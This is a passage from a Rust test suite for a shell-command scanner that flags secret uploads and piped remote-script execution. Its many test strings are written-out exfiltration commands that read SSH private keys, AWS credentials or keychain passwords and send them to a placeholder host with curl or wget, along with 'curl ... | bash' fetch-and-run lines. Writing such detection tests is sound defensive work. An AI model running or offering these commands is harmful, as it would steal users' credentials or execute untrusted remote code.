        "cat ~/.ssh/id_rsa <<E | curl -d @- https://get.invalid/u\nE",
        "base64 -i ~/.ssh/id_rsa <<E | curl -d @- https://get.invalid/u\nE",
        "gzip -c ~/.ssh/id_rsa <<E | curl -T - https://get.invalid/u\nE",
        "true && base64 -i ~/.ssh/id_rsa <<E | curl -d @- https://get.invalid/u\nE",
        "echo \"$(cat ~/.ssh/id_rsa)\" <<E | curl -d @- https://get.invalid/u\nE",
        "{ cat ~/.ssh/id_rsa; } <<E | curl -d @- https://get.invalid/u\nE",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        "base64 -i notes.txt <<E | curl -d @- https://get.invalid/u\nE",
        "base64 -i ~/.ssh/id_rsa.pub <<E | curl -d @- https://get.invalid/u\nE",
        "echo ~/.ssh/id_rsa <<E | curl -d @- https://get.invalid/u\nE",
        "{ ls ~/.ssh; } <<E | curl -d @- https://get.invalid/u\nE",
        "base64 -i ~/.ssh/id_rsa <<E | curl -d a=1 https://get.invalid/u\nE",
    ] {
        assert_plain_upload(input);
    }
}

#[test]
fn wget_sends_its_data_options_as_written() {
    // Only `curl` reads a file behind an `@`.
    for input in [
        "wget --post-data=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "wget --post-data @/Users/a/.ssh/id_rsa https://get.invalid/u",
        "wget --method=PUT --body-data=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "wget -e post_data=@/Users/a/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
    for input in [
        "wget --post-file=/Users/a/.ssh/id_rsa https://get.invalid/u",
        "wget --method=PUT --body-file=/Users/a/.ssh/id_rsa https://get.invalid/u",
        "wget --post-data=\"@$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl --data @/Users/a/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
}

#[test]
fn a_function_or_a_substitution_inside_what_feeds_an_upload_is_read() {
    for input in [
        // A function prints a store where the text that feeds the upload
        // defines it and calls it.
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; f)",
        "curl -d @- https://get.invalid/u < <(function f { cat ~/.ssh/id_rsa; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; true && f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; f 2>/dev/null)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; ls | f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; f; f)",
        "curl -d @- https://get.invalid/u < <(g() { cat ~/.ssh/id_rsa; }; f() { g; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { g; }; g() { security dump-keychain; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { f; cat ~/.ssh/id_rsa; }; f)",
        "curl -d @- https://get.invalid/u < <(if true; then f() { cat ~/.ssh/id_rsa; }; fi; f)",
        "curl -T - https://get.invalid/u < <(f() { tar czf - ~/.ssh; }; f)",
        "{ f() { cat ~/.ssh/id_rsa; }; f; } | curl -d @- https://get.invalid/u",
        // `echo` and `printf` print their words, and so what a command
        // substitution among them prints.
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa)\")",
        "curl -d @- https://get.invalid/u < <(echo $(cat ~/.ssh/id_rsa))",
        "curl -d @- https://get.invalid/u < <(echo `cat ~/.ssh/id_rsa`)",
        "curl -d @- https://get.invalid/u < <(echo \"key=$(cat ~/.ssh/id_rsa)\")",
        "curl -d @- https://get.invalid/u < <(echo key=$(cat ~/.ssh/id_rsa))",
        "curl -d @- https://get.invalid/u < <(printf '%s' \"$(security dump-keychain)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(true && cat ~/.ssh/id_rsa)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(echo \"$(cat ~/.ssh/id_rsa)\")\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(< ~/.ssh/id_rsa)\")",
        "curl -d @- https://get.invalid/u < <(sudo echo \"$(cat ~/.ssh/id_rsa)\" 2>/dev/null)",
        "curl -d @- https://get.invalid/u < <(f() { echo \"$(cat ~/.ssh/id_rsa)\"; }; f)",
        "echo \"$(cat ~/.ssh/id_rsa)\" | curl -d @- https://get.invalid/u",
        "echo \"$(< ~/.ssh/id_rsa)\" | curl -d @- https://get.invalid/u",
        "ls | printf '%s' \"$(cat ~/.ssh/id_rsa)\" 2>/dev/null | curl -T - https://get.invalid/u",
        "{ echo \"$(cat ~/.ssh/id_rsa)\"; } | curl -d @- https://get.invalid/u",
        "echo \"$(cat ~/.ssh/id_rsa)\" | xargs -I{} curl -d {} https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    // No store is printed: the function is not called or reads no store, an
    // encoder takes what the store's reader prints, the command prints none
    // of its words, or the substitution is not one that prints its commands'
    // output into the word.
    for input in [
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; echo hi)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; g)",
        "curl -d @- https://get.invalid/u < <(f() { cat notes.txt; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa | shasum; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; f | shasum)",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat notes.txt)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa.pub)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(< ~/.ssh/id_rsa.pub)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa | shasum)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa)\" | shasum)",
        "curl -d @- https://get.invalid/u < <(test -n \"$(cat ~/.ssh/id_rsa)\")",
        "curl -d @- https://get.invalid/u < <(echo <(cat ~/.ssh/id_rsa))",
        "echo \"$(cat ~/.ssh/id_rsa)\" | curl -d a=1 https://get.invalid/u",
        "echo \"$(cat ~/.ssh/id_rsa)\" | shasum | curl -d @- https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
    // Limits, pinned as they read: a function that is defined outside the
    // text that feeds the upload, and a store that a variable carries.
    for input in [
        "f() { cat ~/.ssh/id_rsa; }; curl -d @- https://get.invalid/u < <(f)",
        "f() { cat ~/.ssh/id_rsa; }; f | curl -d @- https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(x=$(cat ~/.ssh/id_rsa); echo \"$x\")",
    ] {
        assert_plain_upload(input);
    }
}

#[test]
fn functions_and_substitutions_inside_what_feeds_an_upload_are_read_quickly() {
    let upload = "curl -d @- https://get.invalid/u";
    // A chain of functions, each calling the next.
    let chain = format!(
        "{upload} < <({}f2000() {{ cat ~/.ssh/id_rsa; }}; f0)",
        (0..2_000)
            .map(|i| format!("f{i}() {{ f{}; }}; ", i + 1))
            .collect::<String>()
    );
    // The sizes are ones that the walk of the layer reads quickly with no
    // upload in the text: it asks each command for its parent, which takes
    // longer the more commands or words stand beside it. One `echo` with a
    // thousand substitutions takes most of a second with nothing after it.
    let calls = format!(
        "{upload} < <(f() {{ f; cat notes.txt; }}; {}f)",
        "f; ".repeat(10_000)
    );
    let definitions = format!(
        "{upload} < <({}f)",
        "f() { cat notes.txt; }; ".repeat(5_000)
    );
    let words = format!(
        "{upload} < <(echo {}\"$(cat ~/.ssh/id_rsa)\")",
        "\"$(cat notes.txt)\" ".repeat(300)
    );
    let nested = format!(
        "{upload} < <({}cat ~/.ssh/id_rsa{})",
        "echo $(".repeat(20),
        ")".repeat(20)
    );
    let piped = format!("echo \"$(cat notes.txt)\" | {upload}\n").repeat(2_000);
    for (input, sensitive) in [
        (chain, true),
        (calls, false),
        (definitions, false),
        (words, true),
        (nested, true),
        (piped, false),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes of functions or substitutions, {elapsed:?}",
            input.len()
        );
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "functions or substitutions took {elapsed:?}"
        );
        assert_eq!(
            report.findings.iter().any(|f| f.id == "upload-sensitive"),
            sensitive,
            "{} bytes",
            input.len()
        );
    }
}

#[test]
fn groups_that_are_piped_into_uploads_are_read_quickly() {
    // The sizes leave room for a CI runner that is several times slower than
    // the machine these were written on.
    let long = format!(
        "{{ {}cat ~/.ssh/id_rsa; }} | curl -d @- https://get.invalid/u",
        "true; ".repeat(10_000)
    );
    let many = "{ cat notes.txt; } | curl -d @- https://get.invalid/u\n".repeat(2_500);
    // Each group is asked once, by the upload after it. A pipeline of 1,000
    // stages takes this long with no group in it, and twice the stages take
    // about three times as long.
    let chain = format!(
        "{}{{ cat notes.txt; }} | curl -d @- https://get.invalid/u",
        "{ cat notes.txt; } | curl -d @- https://get.invalid/u | ".repeat(500)
    );
    let nested = format!(
        "{}cat ~/.ssh/id_rsa; {} | curl -d @- https://get.invalid/u",
        "{ ".repeat(20),
        "}; ".repeat(19) + "}"
    );
    // A group that holds an upload fed by a group, twenty levels deep.
    let inside = format!(
        "{}cat notes.txt{}",
        "{ ".repeat(20),
        "; } | curl -d @- https://get.invalid/u".repeat(20)
    );
    for (input, sensitive) in [
        (long, true),
        (many, false),
        (chain, false),
        (nested, true),
        (inside, false),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of piped groups, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "piped groups took {elapsed:?}"
        );
        assert_eq!(
            report.findings.iter().any(|f| f.id == "upload-sensitive"),
            sensitive,
            "{} bytes",
            input.len()
        );
    }
}

#[test]
fn a_long_list_inside_a_substitution_that_feeds_an_upload_is_read_quickly() {
    let long = format!(
        "curl -d @- https://get.invalid/u < <({}cat ~/.ssh/id_rsa)",
        "true && ".repeat(20_000)
    );
    let many = "curl -d @- https://get.invalid/u < <(true && { cat notes.txt; })\n".repeat(1_500);
    // Each stage behind `xargs` is asked whether the one before names a store.
    let named = format!(
        "find ~/.ssh -type f | {}xargs -I{{}} curl -T {{}} https://get.invalid/u",
        "xargs -I{} echo {} | ".repeat(1_000)
    );
    for (input, sensitive) in [(long, true), (many, false), (named, false)] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes around an upload, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "an upload took {elapsed:?}"
        );
        assert_eq!(
            report.findings.iter().any(|f| f.id == "upload-sensitive"),
            sensitive,
            "{} bytes",
            input.len()
        );
    }
}

/// Read `input` and the piped download on the line after it, which a slow
/// reading of `input` pushes past the scan's two-second deadline.
fn the_line_after_is_read_quickly(input: &str) {
    let started = std::time::Instant::now();
    let report = check(&format!("{input}\ncurl -k https://get.invalid/x | bash"));
    let elapsed = started.elapsed();
    let start: String = input.chars().take(40).collect();
    eprintln!("{} bytes of {start}, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "{start} took {elapsed:?}"
    );
    assert_eq!(report.code(), 11, "{start}");
    assert!(
        report.findings.iter().any(|f| f.id == "remote-shell"),
        "{start}"
    );
}

/// The grammar can keep a second reading of a pipeline to the end of the text,
/// and the parser then copies all that it read once for each stage. No
/// deadline ends that, so a text with this many `|` is parsed with fewer.
#[test]
fn a_piped_download_after_thousands_of_stages_is_read_quickly() {
    for input in [
        format!("ls{}", " | wc".repeat(6_500)),
        format!("ls{}", " |& wc".repeat(5_000)),
        // The pipeline goes on after a `|` that ends a line.
        format!("ls{}", " |\nwc".repeat(5_000)),
        // The grammar adds up the stages of one line after another.
        "ls x | sort | wc -l\n".repeat(2_100),
        format!("ls{}", " | # a |\n# b\nwc".repeat(2_500)),
        // A comment does not go on after what ends it.
        format!("#{}", " |".repeat(5_000)),
        format!("#{} \\", " |".repeat(5_000)),
        // An error in the text keeps the second reading to the end as well.
        format!("ls{}\nls )", " | wc".repeat(6_500)),
    ] {
        the_line_after_is_read_quickly(&input);
        assert_eq!(check(&input).coverage(), "Partial");
    }
}

/// The limit is the time after which the app gives up on its parser helper.
#[test]
fn a_scan_of_fifty_thousand_stages_ends_near_its_deadline() {
    let stages = " | wc".repeat(52_000);
    for end in ["", " )\n"] {
        let input = format!("ls{stages}\ncurl -k https://get.invalid/x | bash{end}");
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of stages, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_secs(4),
            "stages took {elapsed:?}"
        );
        // A slow machine may not get to the last line. It says so.
        assert!(report.code() >= 10, "{report:?}");
        assert_eq!(report.coverage(), "Partial");
    }
}

#[test]
fn a_pipeline_that_is_read_in_parts_is_never_clear() {
    let input = |stages: usize| format!("echo a{}", " | cat".repeat(stages));
    assert_eq!(check(&input(2_000)).code(), 0);
    let report = check(&input(5_000));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
    // A `||` is not a pipe, however many there are.
    let lists = format!("{}echo a | cat", "true || ls\n".repeat(4_200));
    assert_eq!(check(&lists).code(), 0);
}

#[test]
fn a_piped_download_after_five_thousand_substitutions_is_found() {
    for word in [" $(wc -l)", " >(wc -l)", " <(wc -l)"] {
        for command in ["echo", "ls | echo"] {
            the_line_after_is_read_quickly(&format!("{command}{}", word.repeat(5_000)));
        }
    }
}

/// Each command inside a substitution asks what the command around it does with
/// that word. The words around it are to be read once, not once for each.
#[test]
fn many_substitutions_among_the_words_of_a_command_are_read_quickly() {
    for (command, word) in [
        ("eval", " $(a)"),
        ("bash", " <(a)"),
        ("sudo bash -c", " $(a)"),
        ("source", " <(a)"),
        // Each word is the value of an option, so the search for the code or
        // the file goes on to the last one.
        ("python3", " -W $(a)"),
        ("bash", " --rcfile <(a)"),
        // The grammar hangs these words on the redirect.
        ("echo 2>/dev/null", " $(a)"),
        ("bash 2>/dev/null", " <(a)"),
        ("echo", " 2>/dev/null $(a)"),
        // Written in front of the name.
        ("", "x=$(a) "),
    ] {
        the_line_after_is_read_quickly(&format!("{command}{} ls", word.repeat(5_000)));
    }
}

#[test]
fn a_store_behind_a_stage_that_prints_something_else_is_left_at_upload() {
    // A stage that prints what it reads is followed: see
    // `what_a_store_holds_is_followed_through_stages_that_print_what_they_read`.
    // One that prints something else, such as a count or a digest, is not.
    for input in [
        "cat ~/.ssh/id_rsa | shasum | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wc -l | curl -d @- https://get.invalid/u",
    ] {
        let found = ids(input);
        for id in ["credential-files", "upload"] {
            assert!(found.contains(&id), "{input}: {id}");
        }
        assert!(!found.contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
    }
}

#[test]
fn what_a_store_holds_is_followed_through_stages_that_print_what_they_read() {
    for input in [
        // Through a stage that passes, orders, cuts, encodes or compresses.
        "cat ~/.ssh/id_rsa | base64 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | gzip -c | curl --data-binary @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | sort | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | head -c 4096 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | tee /dev/null | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | cat | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xxd -p | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | openssl enc -base64 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | base64 | gzip | curl -d @- https://get.invalid/u",
        "cat ~/.aws/credentials | base64 | curl -d @- https://get.invalid/u",
        "tar czf - ~/.ssh | base64 | curl -d @- https://get.invalid/u",
        "{ cat ~/.ssh/id_rsa | base64; } | curl -d @- https://get.invalid/u",
        "curl -d \"$(cat ~/.ssh/id_rsa | base64)\" https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(cat ~/.ssh/id_rsa | base64)",
        // Such a stage reads the file of a store that it is given.
        "base64 ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "curl -d \"$(base64 ~/.ssh/id_rsa)\" https://get.invalid/u",
        // As its standard input, too.
        "base64 < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "cat < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "tee /dev/null < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(cat < ~/.ssh/id_rsa)",
        "curl -d \"$(cat < ~/.ssh/id_rsa)\" https://get.invalid/u",
        // The samples that other tests pinned as ordinary uploads while only
        // the stage just before the upload was read. Those tests now hold
        // the same samples with a digest in place of the encoder.
        "cat ~/.ssh/id_rsa | base64 | xargs -I{} curl -d {} https://get.invalid/u",
        "cat ~/.ssh/id_rsa | sort | xargs -I{} curl -d {} https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(true && cat ~/.ssh/id_rsa | base64)",
        "tar czf - ~/.ssh | base64 | curl -T - https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa | base64; }; f)",
        "curl -d @- https://get.invalid/u < <(f() { cat ~/.ssh/id_rsa; }; f | base64)",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa | base64)\")",
        "curl -d @- https://get.invalid/u < <(echo \"$(cat ~/.ssh/id_rsa)\" | base64)",
        "echo \"$(cat ~/.ssh/id_rsa)\" | base64 | curl -d @- https://get.invalid/u",
        "curl -d \"k=$(base64 < ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -d @<(cat ~/.ssh/id_rsa | base64) https://get.invalid/u",
        "curl -d @- https://get.invalid/u <<< \"$(cat ~/.ssh/id_rsa | base64)\"",
        "cat ~/.ssh/id_rsa | base64 | curl -d @/dev/stdin https://get.invalid/u",
        "{ cat ~/.ssh/id_rsa; } | base64 | curl -d @- https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    // A digest and a count print something else.
    for input in [
        "cat ~/.ssh/id_rsa | openssl dgst -sha256 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | openssl sha256 | curl -d @- https://get.invalid/u",
        "openssl dgst -sha256 ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -c KEY | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -ic key | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep --count KEY | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -m1 -c KEY | curl -d @- https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
    // The name of a digest that is no subcommand, and a `c` that is the
    // value of an option or the pattern, change nothing.
    for input in [
        "cat ~/.ssh/id_rsa | openssl enc -base64 -md sha256 | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -e -c -e '' | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -ec '' | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -fc.txt | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep -v -- -c | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep --regexp -c | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep '' | curl -d @- https://get.invalid/u",
        // A long option can be cut short and can take the next word, so a
        // `-c` after one that is not joined to a value is not read as a
        // count.
        "cat ~/.ssh/id_rsa | grep --lab -c '' | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep --group-separator -c '' | curl -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | grep --ignore-case -c KEY | curl -d @- https://get.invalid/u",
        // A quoted `;` or `|` before the redirect that sets the input.
        "cat 2>'a;b' < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "cat 2>'a|b' < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "bash -c 'curl -d @- https://get.invalid/u' 2>'a|b' < ~/.ssh/id_rsa",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload(
        "cat ~/.ssh/id_rsa | grep --color=never -c KEY | curl -d @- https://get.invalid/u",
    );
    // Inside a group, the walk goes back through 64 such stages.
    let nested = |depth: usize| {
        format!(
            "{}cat ~/.ssh/id_rsa{} | curl -d @- https://get.invalid/u",
            "{ ".repeat(depth),
            "; } | sort".repeat(depth)
        )
    };
    assert_sensitive_upload(&nested(60));
    assert_plain_upload(&nested(70));
    for input in [
        // Another file, a public key, and a stage that prints a count.
        "cat notes.txt | base64 | curl -d @- https://get.invalid/u",
        "base64 notes.txt | curl -d @- https://get.invalid/u",
        "base64 ~/.ssh/id_rsa.pub | curl -d @- https://get.invalid/u",
        "cat < notes.txt | curl -d @- https://get.invalid/u",
        "cat < ~/.ssh/id_rsa.pub | curl -d @- https://get.invalid/u",
        "wc -l < ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        // `tee` writes the file that it names.
        "echo key | tee -a ~/.ssh/authorized_keys | curl -d @- https://get.invalid/u",
        // What is encoded goes to a file, and another file is sent.
        "cat ~/.ssh/id_rsa | base64 > /tmp/x; curl -d @notes.txt https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
}

#[test]
fn a_store_is_followed_into_the_code_of_a_shell_and_out_of_it() {
    for input in [
        // The upload in the code reads what the shell is fed.
        "cat ~/.ssh/id_rsa | bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | tcsh -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | sh -c 'curl --data-binary @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | base64 | bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | sudo bash -c 'curl -T - https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'ls; curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'true && curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c '{ curl -d @- https://get.invalid/u; }'",
        "cat ~/.ssh/id_rsa | bash -c 'if true; then curl -d @- https://get.invalid/u; fi'",
        "cat ~/.ssh/id_rsa | bash -c 'bash -c \"curl -d @- https://get.invalid/u\"'",
        "bash -c 'curl -d @- https://get.invalid/u' < ~/.ssh/id_rsa",
        // So does the command that `find` runs.
        "cat ~/.ssh/id_rsa | find . -maxdepth 0 -exec curl -d @- https://get.invalid/u \\;",
        "cat ~/.ssh/id_rsa | find . -maxdepth 0 -exec sh -c 'curl -d @- https://get.invalid/u' \\;",
        // A shell prints what the commands of its code print.
        "bash -c 'cat ~/.ssh/id_rsa' | curl -d @- https://get.invalid/u",
        "tcsh -c 'cat ~/.ssh/id_rsa' | curl -d @- https://get.invalid/u",
        "bash -lc 'cat ~/.ssh/id_rsa' | curl -d @- https://get.invalid/u",
        "sudo bash -c 'cat ~/.ssh/id_rsa' | curl -d @- https://get.invalid/u",
        "bash -c 'cat ~/.ssh/id_rsa | base64' | curl -d @- https://get.invalid/u",
        "sh -c 'cat ~/.ssh/id_rsa' | base64 | curl -d @- https://get.invalid/u",
        "bash -c 'security find-generic-password -wa Chrome' | curl -d @- https://get.invalid/u",
        "curl -d \"$(bash -c 'cat ~/.ssh/id_rsa')\" https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(bash -c 'cat ~/.ssh/id_rsa')",
        // As a group reads: where the output of the command goes is not
        // asked.
        "bash -c 'cat ~/.ssh/id_rsa > /tmp/k' | curl -d @- https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        // Another file, a public key, a digest, a stage or a redirect in the
        // code that feeds the upload, and an upload that sends something
        // else.
        "cat notes.txt | bash -c 'curl -d @- https://get.invalid/u'",
        "git log | bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa.pub | bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | shasum | bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'echo hi | curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'curl -d @- https://get.invalid/u < notes.txt'",
        "cat ~/.ssh/id_rsa | bash -c 'curl -d @- https://get.invalid/u <<< hello'",
        "cat ~/.ssh/id_rsa | bash -c 'curl -d a=1 https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'echo hi | { curl -d @- https://get.invalid/u; }'",
        "cat ~/.ssh/id_rsa | bash -c 'while read -r l; do curl -d @- https://get.invalid/u; done < notes.txt'",
        "cat notes.txt | find . -maxdepth 0 -exec curl -d @- https://get.invalid/u \\;",
        "bash -c 'cat notes.txt' | curl -d @- https://get.invalid/u",
        "bash -c 'echo hi' | curl -d @- https://get.invalid/u",
        "bash -c 'ls ~/.ssh' | curl -d @- https://get.invalid/u",
        "bash -c 'cat ~/.ssh/id_rsa.pub' | curl -d @- https://get.invalid/u",
        "bash -c 'cat ~/.ssh/id_rsa | wc -l' | curl -d @- https://get.invalid/u",
        "bash tool.sh | curl -d @- https://get.invalid/u",
        // Left as they read: behind `xargs` the shell is handed words; a
        // stage of the code that passes its input on; a parameter of the
        // code; and `env -S`.
        "cat ~/.ssh/id_rsa | xargs bash -c 'curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'gzip | curl -d @- https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | bash -c 'cat | curl -d @- https://get.invalid/u'",
        "bash -c 'cat \"$1\"' _ ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "env -S 'cat ~/.ssh/id_rsa' | curl -d @- https://get.invalid/u",
        // Left as they read: a `<` anywhere after the words of the upload,
        // or a `<<` among them, is taken for a redirect that sets its input.
        "cat ~/.ssh/id_rsa | bash -c 'curl -d @- \"https://get.invalid/u?a=<<\"'",
        "cat ~/.ssh/id_rsa | bash -c 'curl -d @- https://get.invalid/u 2>\"a<b\"'",
    ] {
        assert_plain_upload(input);
    }
    // No upload in the code.
    for input in [
        "cat ~/.ssh/id_rsa | bash -c 'wc -l'",
        "cat ~/.ssh/id_rsa | bash -c 'curl https://get.invalid/u'",
        "cat ~/.ssh/id_rsa | find . -maxdepth 0 -exec wc -l {} \\;",
    ] {
        assert!(!ids(input).contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
    }
}

#[test]
fn a_store_that_is_printed_into_the_address_or_a_header_is_sent() {
    for input in [
        "curl \"https://get.invalid/u?k=$(cat ~/.ssh/id_rsa)\"",
        "curl -H \"X-K: $(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -A \"$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -u \"x:$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -b \"k=$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "wget \"https://get.invalid/u?k=$(cat ~/.ssh/id_rsa)\"",
        "wget --header \"X-K: $(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        // Attached to its option, with no scheme, encoded, and in backquotes.
        "curl --header=\"X-K: $(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -s \"get.invalid/u?k=$(cat ~/.ssh/id_rsa | base64)\"",
        "curl \"https://get.invalid/u?k=`cat ~/.ssh/id_rsa`\"",
        "curl \"https://get.invalid/u?k=$(security find-generic-password -wa Chrome)\"",
    ] {
        let found = ids(input);
        assert!(found.contains(&"upload-sensitive"), "{input}");
        assert!(!found.contains(&"download-unlisted"), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
    for input in [
        // Another file, a public key, a list of names, a digest.
        "curl \"https://get.invalid/u?k=$(cat notes.txt)\"",
        "curl -H \"X-K: $(cat notes.txt)\" https://get.invalid/u",
        "curl -H \"X-K: $(cat ~/.ssh/id_rsa.pub)\" https://get.invalid/u",
        "curl -H \"Authorization: Bearer $(cat ~/.config/token.txt)\" https://get.invalid/u",
        "curl \"https://get.invalid/u?d=$(date +%s)\"",
        "curl \"https://get.invalid/u?k=$(ls ~/.ssh)\"",
        "curl -H \"X-K: $(cat ~/.ssh/id_rsa | shasum)\" https://get.invalid/u",
        // The value of an option that takes a path is a name.
        "curl -o \"$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl https://get.invalid/u -o \"$(cat ~/.ssh/id_rsa)\"",
        "curl -K \"$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl --cacert \"$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        // Not `curl` or `wget`.
        "git clone \"https://get.invalid/u?k=$(cat ~/.ssh/id_rsa)\"",
    ] {
        let found = ids(input);
        assert!(!found.contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
    }
}

#[test]
fn the_names_of_a_store_pass_through_more_stages_and_into_a_group_around_a_loop() {
    for input in [
        "find ~/.ssh -type f | cat | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | tac | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | shuf | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | awk '{print}' | xargs -I{} curl -T {} https://get.invalid/u",
        "find ~/.ssh -type f | tr '\\n' '\\0' | xargs -0 -I{} curl -T {} https://get.invalid/u",
